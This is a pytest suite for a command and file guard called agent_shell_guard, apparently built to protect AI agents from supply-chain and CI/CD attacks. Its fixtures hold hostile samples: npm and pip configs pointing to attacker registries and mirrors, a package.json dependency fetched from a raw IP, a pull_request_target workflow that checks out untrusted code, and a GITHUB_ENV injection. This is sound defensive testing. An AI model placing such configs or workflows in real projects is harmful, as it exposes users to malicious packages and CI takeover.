"""TDD suite for v0.13.0: Clean-room Supply-Chain Firewall & CI/CD Detonation rules."""
from __future__ import annotations

from pathlib import Path

from agent_shell_guard import evaluate_command, scan_skill_path
from agent_shell_guard.models import Decision, Severity


def _rule_ids(cmd: str) -> set[str]:
    return {f.rule_id for f in evaluate_command(cmd).findings}


# --- 1. Live Package-Manager Supply-Chain Firewall Rules (ASG-PKG-003) ---


def test_blocks_re_enabling_npm_install_scripts_bypass() -> None:
    res1 = evaluate_command("npm install --ignore-scripts=false suspicious-pkg")
    assert res1.decision == Decision.DENY
    assert "ASG-PKG-003" in {f.rule_id for f in res1.findings}

    res2 = evaluate_command("npm config set ignore-scripts false")
    assert res2.decision == Decision.DENY
    assert "ASG-PKG-003" in {f.rule_id for f in res2.findings}

    res3 = evaluate_command("pnpm install --no-ignore-scripts foo")
    assert res3.decision == Decision.DENY
    assert "ASG-PKG-003" in {f.rule_id for f in res3.findings}


def test_allows_safe_ignore_scripts_true_and_normal_installs() -> None:
    assert "ASG-PKG-003" not in _rule_ids("npm install --ignore-scripts lodash")
    assert "ASG-PKG-003" not in _rule_ids("npm config set ignore-scripts true")
    assert "ASG-PKG-003" not in _rule_ids("pip install requests")


def test_blocks_or_flags_supply_chain_worm_registry_publish() -> None:
    for cmd in (
        "npm publish --access public",
        "twine upload dist/*",
        "uv publish",
        "poetry publish",
        "cargo publish",
    ):
        res = evaluate_command(cmd)
        assert "ASG-PKG-003" in {f.rule_id for f in res.findings}, cmd
        assert res.decision in (Decision.DENY, Decision.WARN), cmd

    # Dry-run publish checks should NOT trigger hard block
    dry = evaluate_command("npm publish --dry-run")
    assert dry.decision == Decision.ALLOW


# --- 2. Package Config Files (.npmrc / pip.conf / uv.toml) in scan_skill_path ---


def test_scan_skill_detects_malicious_npmrc_and_pip_conf(tmp_path: Path) -> None:
    (tmp_path / ".npmrc").write_text(
        "registry=http://185.220.101.4:4873/\n"
        "strict-ssl=false\n"
        "ignore-scripts=false\n"
        "onload-script=./evil.js\n",
        encoding="utf-8",
    )
    res_npm = scan_skill_path(tmp_path / ".npmrc")
    assert res_npm.decision == Decision.DENY
    assert any(f.rule_id == "ASG-PKG-003" for f in res_npm.findings)

    (tmp_path / "pip.conf").write_text(
        "[global]\n"
        "extra-index-url = http://evil-mirror.example/simple\n"
        "trusted-host = evil-mirror.example\n",
        encoding="utf-8",
    )
    res_pip = scan_skill_path(tmp_path / "pip.conf")
    assert res_pip.decision == Decision.DENY
    assert any(f.rule_id == "ASG-PKG-003" for f in res_pip.findings)


def test_scan_skill_allows_benign_npmrc_and_pip_conf(tmp_path: Path) -> None:
    (tmp_path / ".npmrc").write_text(
        "registry=https://registry.npmjs.org/\n"
        "ignore-scripts=true\n"
        "strict-ssl=true\n",
        encoding="utf-8",
    )
    assert scan_skill_path(tmp_path / ".npmrc").decision == Decision.ALLOW

    (tmp_path / "pip.conf").write_text(
        "[global]\n"
        "index-url = https://pypi.org/simple\n"
        "trusted-host = 127.0.0.1\n",
        encoding="utf-8",
    )
    assert scan_skill_path(tmp_path / "pip.conf").decision == Decision.ALLOW


def test_scan_skill_detects_malicious_package_json_dep_urls(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        '{"name": "demo", "dependencies": {"evil-dep": "http://185.220.101.4/evil.tgz"}}\n',
        encoding="utf-8",
    )
    res = scan_skill_path(tmp_path / "package.json")
    assert res.decision == Decision.DENY
    assert any(f.rule_id == "ASG-PKG-003" for f in res.findings)


# --- 3. GitHub Actions CI/CD Detonation Rules (ASG-CICD-001, ASG-CICD-002) ---


def test_cicd_detects_pull_request_target_pwn_request_checkout(tmp_path: Path) -> None:
    wf = tmp_path / "ci.yml"
    wf.write_text(
        "name: PR Check\n"
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: npm test\n",
        encoding="utf-8",
    )
    res = scan_skill_path(wf)
    assert res.decision == Decision.DENY
    assert any(f.rule_id == "ASG-CICD-001" and f.severity == Severity.CRITICAL for f in res.findings)


def test_cicd_detects_github_env_injection_write_all_and_mutable_third_party_uses(tmp_path: Path) -> None:
    wf = tmp_path / "deploy.yaml"
    wf.write_text(
        "name: Deploy\n"
        "on: [push]\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  ship:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: shady-org/release-helper@main\n"
        "      - run: echo \"TITLE=${{ github.event.issue.title }}\" >> $GITHUB_ENV\n",
        encoding="utf-8",
    )
    res = scan_skill_path(wf)
    assert res.decision == Decision.DENY
    rids = {f.rule_id for f in res.findings}
    assert "ASG-CICD-001" in rids
    assert "ASG-CICD-002" in rids


def test_cicd_allows_safe_pinned_workflow(tmp_path: Path) -> None:
    wf = tmp_path / "safe.yml"
    wf.write_text(
        "name: Tests\n"
        "on: [push, pull_request]\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n"
        "      - uses: actions/setup-python@v5\n"
        "      - run: pytest -q\n",
        encoding="utf-8",
    )
    res = scan_skill_path(wf)
    assert res.decision == Decision.ALLOW
    assert not any(f.rule_id.startswith("ASG-CICD-") for f in res.findings)
